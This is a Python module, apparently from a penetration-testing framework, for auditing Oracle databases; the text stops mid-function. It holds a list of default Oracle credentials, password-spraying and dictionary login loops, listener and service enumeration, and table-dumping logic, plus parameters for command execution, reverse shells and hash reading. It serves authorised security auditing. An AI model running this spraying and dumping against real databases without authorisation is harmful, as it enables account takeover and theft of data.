"""Oracle Database audit stage."""

from __future__ import annotations

import base64
import json
import secrets
import socket
import time
from collections.abc import Callable
from contextlib import nullcontext
from pathlib import Path
from typing import Any

from ...clients.oracle import (
    OracleAccountExpiredError,
    OracleAccountLockedError,
    OracleAuditClient,
    OracleAuthError,
    OracleClientError,
    OracleConnectConfig,
    OracleDependencyError,
    OracleReadBudgetError,
    OracleServiceError,
    classify_nne_policy,
    close_quietly,
    connect_oracle,
    normalize_oracle_error,
    oracle_connection_usable,
    oracle_read_denied,
    parse_listener_dump,
    tns_listener_command,
    tns_service_fingerprint,
)
from ...console import Console
from ...discovery_options import DEFAULT_DISCOVER_TIME
from ...discovery_rendering import discovery_color_spans
from ...discovery_sources import SourceRead
from ...discovery_spool import SpoolingRecords
from ...discovery_values import iter_json_chunks
from ...rendering import CountColorRule, RegexColorRule, render_colored_marker_line, render_tagged_detail_line
from ...scheduler import NestedSchedulerCancelled
from ...shell_capture import build_capture_command, is_binary, parse_capture_lines, result_text_lines
from ...show_limits import (
    limit_metadata,
    limit_sequence,
)
from ...stage_runtime import (
    StageTelemetryBuilder,
    merge_stage_records,
)
from ...storage_discovery import DiscoveryCollector
from ...utils import (
    as_dict,
    as_list,
    utc_now_iso,
)

_ORACLE_TAG = "ORACLE"
_STAGE_DETECT_PROTOCOL = "detect_protocol"
_STAGE_AUTH_INFERENCE = "auth_inference_credentials"
_STAGE_ACCESS_CAPABILITIES = "access_capabilities"
_STAGE_DATA = "data"
_ORACLE_DEEP_STATUSES = {"open_no_auth", "valid_credentials", "weak_default_creds"}
_ORACLE_DEFAULT_CREDS: tuple[tuple[str, str], ...] = (
    ("admin", "admin"),
    ("admin", "changeme"),
    ("admin", "oracle"),
    ("admin", "password"),
    ("dbsnmp", "dbsnmp"),
    ("dev", "dev"),
    ("hr", "hr"),
    ("outln", "outln"),
    ("pdbadmin", "oracle"),
    ("pdbadmin", "pdbadmin"),
    ("scott", "scott"),
    ("scott", "tiger"),
    ("sys", "change_on_install"),
    ("sys", "oracle"),
    ("sys", "sys"),
    ("system", "manager"),
    ("system", "oracle"),
    ("system", "system"),
    ("system", "12345678"),
    ("test", "test"),
    ("user", "user"),
)
_ORACLE_DEFAULT_SERVICES = ("FREEPDB1", "ORCLPDB1", "XEPDB1", "ORCL", "XE", "FREE", "PDB1")
_ORACLE_DEFAULT_SIDS = ("FREE", "XE", "ORCLCDB", "ORCL", "PDB1")
_ORACLE_DUMP_SAFETY_LIMIT = 1000


def _clip(text: str, width: int = 140) -> str:
    if len(text) <= width:
        return text
    if width <= 3:
        return text[:width]
    return text[: width - 3] + "..."


def _retry_delay(attempt_index: int) -> float:
    return min(1.50, 0.20 * (2**attempt_index))


def _is_transient_oracle_connect_error(error: str | None) -> bool:
    lowered = str(error or "").lower()
    return any(
        token in lowered
        for token in (
            "connection refused",
            "listener is not available",
            "cannot connect",
            "timed out",
            "timeout",
            "connection reset",
            "closed the connection",
        )
    )


def _nxc_prefix(record: dict[str, Any]) -> str:
    host = _clip(str(record.get("host") or "-"), 64)
    port = str(record.get("port") or "-")
    return f"{_ORACLE_TAG:<8}\t{host}\t{port}\t"


def _read_list_arg(value: str | None) -> list[str]:
    raw = str(value or "").strip()
    if not raw:
        return []
    path = Path(raw)
    if path.is_file():
        values = [line.strip() for line in path.read_text(encoding="utf-8").splitlines()]
    else:
        values = [part.strip() for part in raw.split(",")]
    result: list[str] = []
    seen: set[str] = set()
    for item in values:
        if not item or item.startswith("#") or item in seen:
            continue
        seen.add(item)
        result.append(item)
    return result


def _load_combo_file(path: str | None) -> list[dict[str, Any]]:
    raw = str(path or "").strip()
    if not raw:
        return []
    entries: list[dict[str, Any]] = []
    with open(raw, encoding="utf-8") as fh:
        for line_no, raw_line in enumerate(fh, start=1):
            line = raw_line.strip()
            if not line or line.startswith("#"):
                continue
            if ":" not in line:
                raise ValueError(f"{raw}:{line_no}: expected username:password")
            username, password = line.split(":", 1)
            username = username.strip()
            if not username:
                raise ValueError(f"{raw}:{line_no}: username must not be empty")
            entries.append({"username": username, "password": password.strip(), "default": False, "source": "combo"})
    if not entries:
        raise ValueError(f"{raw}: combo file is empty")
    return entries


def _credential_runs(
    username: str | None,
    password: str | None,
    *,
    defcreds: bool,
    combo_list: str | None = None,
    user_list: str | None = None,
    pass_list: str | None = None,
    spray_passwords: bool = False,
) -> list[dict[str, Any]]:
    runs: list[dict[str, Any]] = []
    seen: set[tuple[str | None, str | None]] = set()

    def add(user: str | None, secret: str | None, *, default: bool = False, source: str = "explicit") -> None:
        pair = (user, secret)
        if pair in seen:
            return
        seen.add(pair)
        runs.append({"username": user, "password": secret, "default": default, "source": source})

    if username is not None or password is not None:
        add(username, password, source="explicit")
    for entry in _load_combo_file(combo_list):
        add(entry["username"], entry["password"], source="combo")
    users = _read_list_arg(user_list)
    passwords = _read_list_arg(pass_list)
    if users or passwords:
        if not users or not passwords:
            raise ValueError("--user-list and --pass-list must be provided together")
        if spray_passwords:
            for secret in passwords:
                for user in users:
                    add(user, secret, source="spray")
        else:
            for user in users:
                for secret in passwords:
                    add(user, secret, source="dictionary")
    if defcreds:
        for user, secret in _ORACLE_DEFAULT_CREDS:
            add(user, secret, default=True, source="default")
    return runs


def _target_candidates(
    service: str | None, sid: str | None, service_list: str | None, sid_list: str | None
) -> list[dict[str, str | None]]:
    candidates: list[dict[str, str | None]] = []
    seen: set[tuple[str | None, str | None]] = set()

    def add(service_name: str | None, sid_name: str | None) -> None:
        key = (service_name, sid_name)
        if key in seen:
            return
        seen.add(key)
        candidates.append({"service": service_name, "sid": sid_name})

    if service:
        add(str(service), None)
    if sid:
        add(None, str(sid))
    for item in _read_list_arg(service_list):
        add(item, None)
    for item in _read_list_arg(sid_list):
        add(None, item)
    if not candidates:
        for item in _ORACLE_DEFAULT_SERVICES:
            add(item, None)
        for item in _ORACLE_DEFAULT_SIDS:
            add(None, item)
    return candidates


def _protocols(protocol: str, port: int) -> list[str]:
    if protocol == "tcp":
        return ["tcp"]
    if protocol == "tcps":
        return ["tcps"]
    return ["tcps", "tcp"] if int(port) == 2484 else ["tcp", "tcps"]


def _base_record(host: str, port: int, *, service: str | None, sid: str | None, protocol: str) -> dict[str, Any]:
    return {
        "timestamp": utc_now_iso(),
        "service": "oracle",
        "host": host,
        "port": int(port),
        "is_oracle": False,
        "status": "fail",
        "auth_required": None,
        "transport_mode": protocol,
        "tls_supported": None,
        "listener_restricted": None,
        "listener_password_protected": None,
        "connect_service": service,
        "connect_sid": sid,
        "service_candidates": [],
        "sid_candidates": [],
        "listener_targets": [],
        "listener_services": [],
        "listener_sids": [],
        "listener_dump": None,
        "nne_check": None,
        "server_version": None,
        "banner": None,
        "cdb_name": None,
        "con_name": None,
        "pdbs": [],
        "users": [],
        "roles": [],
        "privileges": [],
        "schemas": [],
        "tables": [],
        "rows": [],
        "query_rows": [],
        "privesc_findings": [],
        "privesc_chain": [],
        "privesc_chain_executed": [],
        "exec_result": None,
        "file_results": [],
        "wallet_findings": [],
        "hashes": [],
        "sensitive_findings": [],
        "db_links": [],
        "credential_attempts": [],
        "provided_credentials": False,
        "provided_username": None,
        "provided_password": None,
        "effective_username": None,
        "defcreds_enabled": False,
        "capabilities": {},
        "elapsed_ms": None,
        "error": None,
    }


def _open_client(
    host: str,
    port: int,
    *,
    service: str | None,
    sid: str | None,
    protocol: str,
    timeout: float,
    wallet: str | None,
    ssl_server_dn: str | None,
    insecure: bool,
    username: str | None,
    password: str | None,
    as_sysdba: bool = False,
) -> OracleAuditClient:
    config = OracleConnectConfig(
        host=host,
        port=port,
        service=service,
        sid=sid,
        protocol=protocol,
        wallet=wallet,
        ssl_server_dn=ssl_server_dn,
        insecure=insecure,
    )
    conn = connect_oracle(
        config,
        username=username,
        password=password,
        mode="sysdba" if as_sysdba else None,
        timeout=timeout,
    )
    return OracleAuditClient(conn)


def _try_probe_target(
    host: str,
    port: int,
    timeout: float,
    *,
    protocol: str,
    service: str | None,
    sid: str | None,
    service_list: str | None = None,
    sid_list: str | None = None,
    wallet: str | None,
    ssl_server_dn: str | None,
    insecure: bool,
) -> tuple[OracleAuditClient | None, str | None]:
    try:
        # Oracle does not support anonymous DB sessions. A no-credential
        # oracledb.connect() can fail locally before touching the network, so
        # detect-pass must probe listener reachability independently.
        with socket.create_connection((host, int(port)), timeout=max(0.1, float(timeout))):
            return None, "authentication required"
    except OSError as exc:
        return None, normalize_oracle_error(exc)


def _try_credentials(
    host: str,
    port: int,
    timeout: float,
    *,
    protocol: str,
    service: str | None,
    sid: str | None,
    service_list: str | None = None,
    sid_list: str | None = None,
    wallet: str | None,
    ssl_server_dn: str | None,
    insecure: bool,
    as_sysdba: bool,
    credential_candidates: list[dict[str, Any]],
    selected_client_handoff: list[tuple[dict[str, Any], OracleAuditClient]] | None = None,
) -> tuple[dict[str, Any] | None, list[dict[str, Any]], str | None]:
    if selected_client_handoff:
        raise ValueError("selected Oracle client handoff must start empty")
    attempts: list[dict[str, Any]] = []
    selected: dict[str, Any] | None = None
    terminal_status: str | None = None
    locked_users: set[str] = set()
    for candidate in credential_candidates:
        username = str(candidate.get("username") or "")
        if username.casefold() in locked_users:
            continue
        password = None if candidate.get("password") is None else str(candidate.get("password"))
        client: OracleAuditClient | None = None
        try:
            client = _open_client(
                host,
                port,
                service=service,
                sid=sid,
                protocol=protocol,
                timeout=timeout,
                wallet=wallet,
                ssl_server_dn=ssl_server_dn,
                insecure=insecure,
                username=username,
                password=password,
                as_sysdba=as_sysdba,
            )
            client.current_context()
            attempt = {
                "username": username,
                "password": password,
                "ok": True,
                "default": bool(candidate.get("default")),
                "source": candidate.get("source") or "explicit",
                "error": None,
                "credential_state": "valid",
            }
            from ...server_implementation import oracle_implementation

            banner_probe = getattr(client, "server_banner", None)
            if callable(banner_probe):
                try:
                    implementation = oracle_implementation(banner_probe())
                except NestedSchedulerCancelled as exc:
                    # The identity query already completed. Preserve that
                    # proof, but do not start another login or metadata read.
                    reason = str(exc).strip() or "cancelled"
                    attempt["cancelled_reason"] = reason
                    attempt["credential_capabilities"] = {"implementation_probe_error": reason}
                    attempts.append(attempt)
                    return selected or attempt, attempts, "cancelled"
                except Exception as exc:
                    attempt["credential_capabilities"] = {"implementation_probe_error": normalize_oracle_error(exc)}
                else:
                    if implementation is not None:
                        attempt["credential_capabilities"] = {"server_implementation": implementation}
            attempts.append(attempt)
            if selected is None:
                selected = attempt
                if selected_client_handoff is not None:
                    selected_client_handoff.append((attempt, client))
                    client = None  # Ownership transfers to this call's metadata consumer.
        except NestedSchedulerCancelled as exc:
            reason = str(exc).strip() or "cancelled"
            attempts.append(
                {
                    "username": username,
                    "password": password,
                    "ok": None,
                    "default": bool(candidate.get("default")),
                    "source": candidate.get("source") or "explicit",
                    "error": reason,
                    "credential_state": "unverified",
                    "cancelled_reason": reason,
                }
            )
            return selected, attempts, "cancelled"
        except OracleAccountLockedError as exc:
            terminal_status = "account_locked"
            locked_users.add(username.casefold())
            attempts.append(
                {
                    "username": username,
                    "password": password,
                    "ok": None,
                    "default": bool(candidate.get("default")),
                    "source": candidate.get("source") or "explicit",
                    "error": normalize_oracle_error(exc),
                    "status": "account_locked",
                    "credential_state": "unverified",
                }
            )
        except OracleAccountExpiredError as exc:
            terminal_status = "account_expired"
            attempts.append(
                {
                    "username": username,
                    "password": password,
                    "ok": None,
                    "default": bool(candidate.get("default")),
                    "source": candidate.get("source") or "explicit",
                    "error": normalize_oracle_error(exc),
                    "status": "account_expired",
                    "credential_state": "unverified",
                }
            )
        except OracleAuthError as exc:
            attempts.append(
                {
                    "username": username,
                    "password": password,
                    "ok": False,
                    "default": bool(candidate.get("default")),
                    "source": candidate.get("source") or "explicit",
                    "error": normalize_oracle_error(exc),
                    "credential_state": "invalid",
                }
            )
        except Exception as exc:
            attempts.append(
                {
                    "username": username,
                    "password": password,
                    "ok": None,
                    "default": bool(candidate.get("default")),
                    "source": candidate.get("source") or "explicit",
                    "error": normalize_oracle_error(exc),
                    "credential_state": "unverified",
                }
            )
        finally:
            if client is not None:
                client.close()
    return selected, attempts, terminal_status


def _probe_listener_targets(
    host: str,
    port: int,
    timeout: float,
    *,
    protocol_candidates: list[str],
    target_candidates: list[dict[str, str | None]],
    wallet: str | None,
    ssl_server_dn: str | None,
    insecure: bool,
    stop_on_available: bool = False,
) -> list[dict[str, Any]]:
    results: list[dict[str, Any]] = []
    for proto in protocol_candidates:
        for candidate in target_candidates:
            service = candidate.get("service")
            sid = candidate.get("sid")
            row: dict[str, Any] = {
                "protocol": proto,
                "service": service,
                "sid": sid,
                "status": "fail",
                "exists": None,
                "auth_required": None,
                "error": None,
            }
            client: OracleAuditClient | None = None
            try:
                client = _open_client(
                    host,
                    port,
                    service=service,
                    sid=sid,
                    protocol=proto,
                    timeout=timeout,
                    wallet=wallet,
                    ssl_server_dn=ssl_server_dn,
                    insecure=insecure,
                    username="REDPOSTURE_PROBE",
                    password="redposture-probe-password",
                )
                row.update(
                    {
                        "status": "accepted",
                        "exists": True,
                        "auth_required": None,
                        "auth_required_reason": "explicit probe credentials accepted; anonymous access was not tested",
                    }
                )
            except NestedSchedulerCancelled:
                raise
            except (OracleAuthError, OracleAccountLockedError, OracleAccountExpiredError) as exc:
                row.update(
                    {
                        "status": "available",
                        "exists": True,
                        "auth_required": True,
                        "error": normalize_oracle_error(exc),
                    }
                )
            except OracleServiceError as exc:
                error = normalize_oracle_error(exc)
                if "restricted" in error:
                    row.update({"status": "restricted", "exists": True, "auth_required": True, "error": error})
                else:
                    row.update({"status": "unknown", "exists": False, "auth_required": None, "error": error})
            except Exception as exc:
                row.update(
                    {"status": "fail", "exists": None, "auth_required": None, "error": normalize_oracle_error(exc)}
                )
            finally:
                if client is not None:
                    client.close()
            results.append(row)
            if stop_on_available and row["status"] in {"accepted", "available", "restricted"}:
                return results
    return results


def _probe_listener_dump(
    host: str,
    port: int,
    timeout: float,
    *,
    protocol: str,
    insecure: bool,
    status_response: dict[str, Any] | None = None,
) -> dict[str, Any]:
    status = status_response or tns_listener_command(
        host, port, "status", timeout=timeout, protocol=protocol, insecure=insecure
    )
    services = tns_listener_command(host, port, "services", timeout=timeout, protocol=protocol, insecure=insecure)
    dump = parse_listener_dump(status, services)
    dump["protocol"] = protocol
    return dump


def _listener_probe_is_oracle(rows: list[dict[str, Any]]) -> bool:
    return any(str(row.get("status") or "") in {"accepted", "available", "unknown", "restricted"} for row in rows)


def _status_confirms_oracle(response: dict[str, Any]) -> bool:
    if not response.get("ok"):
        return False
    text = str(response.get("text") or "").upper()
    return bool(
        response.get("listener_password_protected")
        or response.get("listener_restricted")
        or any(token in text for token in ("TNSLSNR", "TNS-", "(VSNNUM=", "(ERR=", "(SERVICE_NAME="))
    )


def _select_listener_target(rows: list[dict[str, Any]]) -> dict[str, Any] | None:
    for preferred_status in ("accepted", "available", "restricted", "unknown"):
        for row in rows:
            if row.get("status") == preferred_status:
                return row
    return rows[0] if rows else None


def _retained_oracle_context(client: OracleAuditClient, timeout: float) -> dict[str, Any]:
    """Check an idle authenticated session without an unlimited SDK round trip."""
    connection = getattr(client, "connection", None)
    if connection is None:
        return client.current_context()
    if not oracle_connection_usable(connection):
        raise OracleClientError("Retained Oracle connection is no longer usable")
    previous_timeout = connection.call_timeout
    configured_ms = max(1, int(timeout * 1000))
    previous_ms = int(previous_timeout or 0)
    connection.call_timeout = min(previous_ms, configured_ms) if previous_ms > 0 else configured_ms
    try:
        return client.current_context()
    finally:
        # A failed round trip may invalidate native connection properties.
        if oracle_connection_usable(connection):
            connection.call_timeout = previous_timeout


def _collect_oracle_data(
    client: OracleAuditClient,
    *,
    host: str,
    port: int,
    protocol: str,
    insecure: bool,
    listener_dump: bool = False,
    nne_check: bool = False,
    show_pdbs: bool,
    show_users: bool,
    show_roles: bool,
    show_privs: bool,
    show_schemas: bool,
    show_tables: bool,
    schema: str | None,
    table: str | None,
    dump_rows: bool,
    dump_limit: int | None,
    query: str | None,
    privesc_check: bool,
    privesc_chain: bool,
    exec_cmd: str | None,
    exec_method: str,
    reverse_shell: str | None,
    reverse_shell_type: str,
    fs_mode: str = "auto",
    os_read: str | None,
    os_write: str | None,
    download: str | None,
    delete: str | None,
    wallet_search: bool,
    hashes: bool,
    sensitive_scan: bool,
    dblink_check: bool,
    discover: bool = False,
    discover_time: float | None = None,
    discover_max_bytes: int | None = None,
    discovery_started_at: float | None = None,
    discover_implicit_dump: bool = False,
    discover_ctx: Any | None = None,
    on_discovery_ready: Callable[[dict[str, Any]], None] | None = None,
    verified_context: dict[str, Any] | None = None,
    discovery_proof: dict[str, Any] | None = None,
    partial_state: dict[str, Any] | None = None,
) -> dict[str, Any]:
    context: dict[str, Any] = {}
    banner: dict[str, Any] = {}
    data: dict[str, Any] = {
        "pdbs": [],
        "users": [],
        "roles": [],
        "privileges": [],
        "schemas": [],
        "tables": [],
        "rows": [],
        "query_rows": [],
        "listener_dump": None,
        "nne_check": None,
        "privesc_findings": [],
        "privesc_chain": [],
        "privesc_chain_executed": [],
        "exec_result": None,
        "file_results": [],
        "wallet_findings": [],
        "hashes": [],
        "sensitive_findings": [],
        "db_links": [],
        "capabilities": {},
        "error": None,
    }
    fields = (
        "can_query",
        "can_list_users",
        "can_list_tables",
        "can_privesc_check",
        "can_read_hashes",
        "can_list_dblinks",
    )
    data["capabilities"] = dict.fromkeys(fields)
    data["capability_evidence"] = {
        field: {"state": "not_requested", "scope": None, "complete": False, "error": None} for field in fields
    }
    collector: DiscoveryCollector | None = None

    def interrupted(reason: str) -> dict[str, Any]:
        planned = {
            "can_query": True,
            "can_list_users": show_users,
            "can_list_tables": show_tables or dump_rows,
            "can_privesc_check": privesc_check or privesc_chain,
            "can_read_hashes": hashes,
            "can_list_dblinks": dblink_check,
        }
        for field, requested in planned.items():
            if requested and data["capability_evidence"][field]["state"] == "not_requested":
                save_capability(
                    field, None, "requested read not reached", "not checked: " + reason, complete=False, attempted=False
                )
        data.update(partial=True, cancelled=True, cancelled_phase="data", operational_failure=True)
        prior_error = data.get("error")
        data["error"] = (str(prior_error) + "; " if prior_error else "") + reason
        if discover:
            data["discover_partial"] = True
            data["discover_reasons"].append(reason)
            if collector is not None:
                collector.partial("oracle", reason)
                data["content_discovery"] = collector.result()
        return data

    if partial_state is not None:
        partial_state.update(data=data, interrupted=interrupted)

    def save_capability(
        field: str, value: bool | None, scope: str, error: str | None = None, *, complete: bool = True, **extra: Any
    ) -> None:
        data["capabilities"][field] = value
        data["capability_evidence"][field] = {
            "state": "allowed" if value is True else "denied" if value is False else "unknown",
            "scope": scope,
            "complete": complete,
            "error": error,
            **extra,
        }

    def read_capability(field: str, scope: str, read: Callable[[], Any]) -> Any:
        traces = getattr(client, "read_evidence", None)
        if isinstance(traces, dict):
            traces.pop(field, None)
        try:
            rows = read()
            if not isinstance(rows, list):
                raise OracleClientError("malformed read result")
        except NestedSchedulerCancelled as exc:
            trace = traces.get(field) if isinstance(traces, dict) else None
            allowed = trace.get("allowed") if isinstance(trace, dict) else None
            if field == "can_privesc_check" and isinstance(trace, dict) and isinstance(trace.get("partial_rows"), list):
                data["privesc_findings"] = trace["partial_rows"]
            save_capability(
                field,
                allowed if type(allowed) is bool else None,
                str(trace.get("scope") or scope) if isinstance(trace, dict) else scope,
                str(exc).strip() or "cancelled",
                complete=isinstance(trace, dict) and trace.get("complete") is True,
                attempted=True,
            )
            raise
        except Exception as exc:
            reason = str(exc).strip() or type(exc).__name__
            save_capability(field, False if oracle_read_denied(exc) else None, scope, reason, complete=False)
            rows = []
        else:
            trace = traces.get(field) if isinstance(traces, dict) else None
            if isinstance(trace, dict):
                allowed = trace.get("allowed")
                save_capability(
                    field,
                    allowed if type(allowed) is bool else None,
                    str(trace.get("proof_scope") or trace.get("scope") or scope),
                    trace.get("error") or trace.get("incomplete_reason"),
                    complete=trace.get("complete") is True,
                    attempts=trace.get("attempts", []),
                    result_scope=trace.get("result_scope"),
                )
            elif field == "can_privesc_check":
                errors = [str(row.get("error") or "") for row in rows if isinstance(row, dict)]
                completed = (
                    bool(rows)
                    and len(errors) == len(rows)
                    and not any(errors)
                    and all(isinstance(row, dict) and type(row.get("result")) is bool for row in rows)
                )
                denied = (
                    bool(errors) and len(errors) == len(rows) and all(oracle_read_denied(error) for error in errors)
                )
                save_capability(
                    field,
                    True if completed else False if denied else None,
                    scope,
                    "; ".join(error for error in errors if error)
                    or (None if completed else "no completed privilege-check results"),
                    complete=completed,
                )
            else:
                limit = 1000 if field == "can_list_tables" else None
                bounded = limit is not None and len(rows) >= limit
                save_capability(
                    field,
                    True,
                    scope,
                    f"row_limit:{limit}" if bounded else None,
                    complete=not bounded,
                    observed_count=len(rows),
                )
        evidence = data["capability_evidence"][field]
        if evidence["state"] != "allowed":
            reason = evidence["error"] or f"{scope}: read unavailable"
            data["error"] = data.get("error") or reason
            data["partial"] = True
            if discover:
                data["discover_partial"] = True
                data["discover_reasons"].append(f"{field}: {reason}")
                if collector is not None:
                    collector.partial("oracle", f"{field}: {reason}")
        return rows

    if discover:
        data["rows"] = SpoolingRecords()
        data["tables"] = SpoolingRecords()
        data["discover_partial"] = False
        data["discover_reasons"] = []
    discover_deadline = (
        (discovery_started_at if discovery_started_at is not None else time.monotonic())
        + float(discover_time or DEFAULT_DISCOVER_TIME)
        if discover
        else None
    )
    try:
        context = verified_context if verified_context is not None else client.current_context()
        if not isinstance(context, dict):
            raise OracleClientError("malformed session context")
        save_capability("can_query", True, "completed USERENV query from DUAL")
    except NestedSchedulerCancelled:
        raise
    except Exception as exc:
        data["error"] = normalize_oracle_error(exc)
        context = {}
        save_capability(
            "can_query", None, "USERENV query from DUAL", str(exc).strip() or type(exc).__name__, complete=False
        )
    try:
        banner = client.server_banner()
    except NestedSchedulerCancelled:
        raise
    except Exception:
        banner = {}
    if discover and on_discovery_ready is not None:
        on_discovery_ready({"server_version": banner.get("version"), "con_name": context.get("con_name")})

    if listener_dump:
        data["listener_dump"] = _probe_listener_dump(
            host,
            port,
            1.5,
            protocol="tcps" if str(protocol).lower() == "tcps" else "tcp",
            insecure=insecure,
        )
    if nne_check:
        tcp_status = tns_listener_command(host, port, "ping", timeout=1.0, protocol="tcp", insecure=insecure)
        tcps_status = tns_listener_command(host, port, "ping", timeout=1.0, protocol="tcps", insecure=True)
        data["nne_check"] = classify_nne_policy(
            tcp_available=bool(tcp_status.get("ok")),
            tcps_available=bool(tcps_status.get("ok")),
            banners=client.network_service_banners(),
        )

    if show_pdbs:
        data["pdbs"] = client.list_pdbs()
    if show_users:
        data["users"] = read_capability("can_list_users", "visible user catalogue", client.list_users)
    if show_roles:
        data["roles"] = client.list_roles()
    if show_privs:
        data["privileges"] = client.list_privileges()
    if show_schemas:
        data["schemas"] = client.list_schemas()
    from .completed_discovery import build_collector

    collector = (
        build_collector(
            discover_ctx, discovery_proof or {"status": "valid_credentials"}, client, fallback=DiscoveryCollector
        )
        if discover and discover_ctx is not None
        else None
    )

    if collector is not None:
        collector.declare_sources("table_catalog", "table_rows", "query_rows")
        for reason in data.get("discover_reasons", []):
            collector.partial("oracle", reason)

    def _mark_discover_partial(reason: str) -> None:
        data["discover_partial"] = True
        if reason not in data["discover_reasons"]:
            data["discover_reasons"].append(reason)
        if collector is not None:
            collector.partial("oracle", reason)

    def _next_discovery_item(items: Any) -> Any:
        if collector is not None and not collector.allowed():
            raise OracleReadBudgetError("discover_time")
        connection = getattr(client, "connection", None)
        if (
            discover_deadline is None
            or connection is None
            or not oracle_connection_usable(connection)
            or not hasattr(connection, "call_timeout")
        ):
            return next(items)
        previous_timeout = connection.call_timeout
        remaining_ms = max(1, int((discover_deadline - time.monotonic()) * 1000))
        prior_ms = int(previous_timeout or 0)
        connection.call_timeout = min(prior_ms, remaining_ms) if prior_ms > 0 else remaining_ms
        try:
            return next(items)
        finally:
            if oracle_connection_usable(connection):
                connection.call_timeout = previous_timeout

    def _read_discovery_table(owner: str, name: str, limit: int) -> bool:
        with (
            collector.source_attempt("oracle.table_rows", scope="complete_selected_table_row_streams")
            if collector is not None
            else nullcontext() as evidence
        ):
            before = collector.partial_events if collector is not None else 0
            stopped = _read_discovery_table_inner(owner, name, limit, evidence)
            if evidence is not None and collector is not None and not stopped and collector.partial_events == before:
                evidence.accept()
            return stopped

    def _read_discovery_table_inner(owner: str, name: str, limit: int, evidence: SourceRead | None) -> bool:
        stream = getattr(client, "iter_table_rows", None)
        streaming = callable(stream)
        try:
            stream_options = {"deadline": discover_deadline} if isinstance(client, OracleAuditClient) else {}
            rows = iter(
                stream(owner, name, **stream_options)
                if callable(stream)
                else client.dump_table(owner, name, limit=limit)
            )
        except OracleReadBudgetError as exc:
            _mark_discover_partial(str(exc))
            return True
        except NestedSchedulerCancelled:
            raise
        except Exception as exc:
            denied = "ORA-01031" in str(exc)
            if evidence is not None and denied:
                evidence.status = 403
            _mark_discover_partial(f"{owner}.{name}: " + ("access_denied" if denied else "read failed"))
            return False
        row_limit = None if discover_implicit_dump and streaming else limit
        count = 0
        try:
            while True:
                if discover_deadline is not None and time.monotonic() >= discover_deadline:
                    _mark_discover_partial("discovery budget reached")
                    return True
                if row_limit is not None and count >= row_limit:
                    _mark_discover_partial(f"{owner}.{name}: row limit reached")
                    return False
                try:
                    row = _next_discovery_item(rows)
                except StopIteration:
                    return False
                item = {"schema": owner, "table": name, "row": row}
                if discover_deadline is not None and time.monotonic() >= discover_deadline:
                    _mark_discover_partial("discovery budget reached")
                    return True
                data["rows"].append(item)
                count += 1
                if collector is not None and not collector.add(f"table.{owner}.{name}", row):
                    _mark_discover_partial(
                        "discover_time" if time.monotonic() >= collector.deadline else "source_scan_incomplete"
                    )
                    return True
        except OracleReadBudgetError as exc:
            _mark_discover_partial(str(exc))
            return True
        except NestedSchedulerCancelled:
            raise
        except Exception as exc:
            denied = "ORA-01031" in str(exc)
            if evidence is not None and denied:
                evidence.status = 403
            _mark_discover_partial(f"{owner}.{name}: " + ("access_denied" if denied else "read failed"))
            return False
        finally:
            close = getattr(rows, "close", None)
            if callable(close):
                close()

    if show_tables or dump_rows:
        with (
            collector.source_attempt("oracle.table_catalog", scope="visible_tables_in_selected_schema", content=False)
            if collector is not None
            else nullcontext() as catalog_evidence
        ):
            catalog_before = collector.partial_events if collector is not None else 0
            if discover_deadline is not None and time.monotonic() >= discover_deadline:
                _mark_discover_partial("discovery budget reached")
                save_capability(
                    "can_list_tables", None, "ALL_TABLES in selected schema", "discover_time", complete=False
                )
            elif discover and callable(getattr(client, "iter_tables", None)):
                tables = None
                table_complete = False
                table_error = None
                table_denied = False
                try:
                    tables = (
                        client.iter_tables(schema, deadline=discover_deadline)
                        if isinstance(client, OracleAuditClient)
                        else client.iter_tables(schema)
                    )
                    while True:
                        if discover_deadline is not None and time.monotonic() >= discover_deadline:
                            table_error = "discover_time"
                            _mark_discover_partial("discovery budget reached")
                            break
                        try:
                            visible = _next_discovery_item(tables)
                        except StopIteration:
                            table_complete = True
                            break
                        if discover_deadline is not None and time.monotonic() >= discover_deadline:
                            table_error = "discover_time"
                            _mark_discover_partial("discovery budget reached")
                            break
                        data["tables"].append(visible)
                except OracleReadBudgetError as exc:
                    table_error = str(exc)
                    _mark_discover_partial(str(exc))
                except NestedSchedulerCancelled as exc:
                    save_capability(
                        "can_list_tables",
                        True if len(data["tables"]) else None,
                        "ALL_TABLES in selected schema",
                        str(exc).strip() or "cancelled",
                        complete=False,
                        attempted=True,
                    )
                    raise
                except Exception as exc:
                    table_error = str(exc).strip() or type(exc).__name__
                    table_denied = oracle_read_denied(exc)
                    denied = "ORA-01031" in str(exc)
                    if catalog_evidence is not None and denied:
                        catalog_evidence.status = 403
                    _mark_discover_partial("table catalog: access_denied" if denied else "table catalog read failed")
                finally:
                    close = getattr(tables, "close", None)
                    if callable(close):
                        try:
                            close()
                        except NestedSchedulerCancelled:
                            raise
                        except Exception as exc:
                            table_error = (table_error + "; " if table_error else "") + str(exc)
                            table_complete = False
                            _mark_discover_partial("table catalog cleanup failed")
                save_capability(
                    "can_list_tables",
                    True if table_complete or len(data["tables"]) else False if table_denied else None,
                    "ALL_TABLES in selected schema",
                    table_error,
                    complete=table_complete,
                    observed_count=len(data["tables"]),
                )
            else:
                data["tables"] = read_capability(
                    "can_list_tables", "ALL_TABLES in selected schema", lambda: client.list_tables(schema)
                )
                if discover and len(data["tables"]) >= 1000:
                    _mark_discover_partial("table catalog limit reached")
            own_schema = str(context.get("session_user") or "").upper()
            selected_schema = str(schema or "").upper()
            if (
                discover
                and dump_rows
                and not table
                and not data["tables"]
                and not data["discover_partial"]
                and (not selected_schema or selected_schema != own_schema)
            ):
                # An empty visible catalog does not prove that a selected schema
                # contains no tables; the account may simply lack SELECT grants.
                data["discover_unavailable"] = True
            if catalog_evidence is not None and collector is not None and collector.partial_events == catalog_before:
                catalog_evidence.accept()
    if dump_rows:
        limit = dump_limit if dump_limit is not None else _ORACLE_DUMP_SAFETY_LIMIT
        target_schema = schema
        target_table = table
        if discover and not target_table:
            # Discovery reads every visible table in the selected schema, or
            # every visible schema when none was selected. The ordinary --dump
            # path below picks one table for interactive inspection.
            for visible in as_list(data.get("tables")):
                if discover_deadline is not None and time.monotonic() >= discover_deadline:
                    _mark_discover_partial("discovery budget reached")
                    break
                owner = (
                    str(visible.get("owner") or visible.get("schema_name") or "") if isinstance(visible, dict) else ""
                )
                name = str(visible.get("table_name") or "") if isinstance(visible, dict) else ""
                if not owner or not name:
                    _mark_discover_partial("table identity unavailable")
                    continue
                if _read_discovery_table(owner, name, limit):
                    break
        else:
            if not target_schema or not target_table:
                table_rows = as_list(data.get("tables"))
                if target_table:
                    table_rows = [row for row in table_rows if str(row.get("table_name") or "") == target_table]
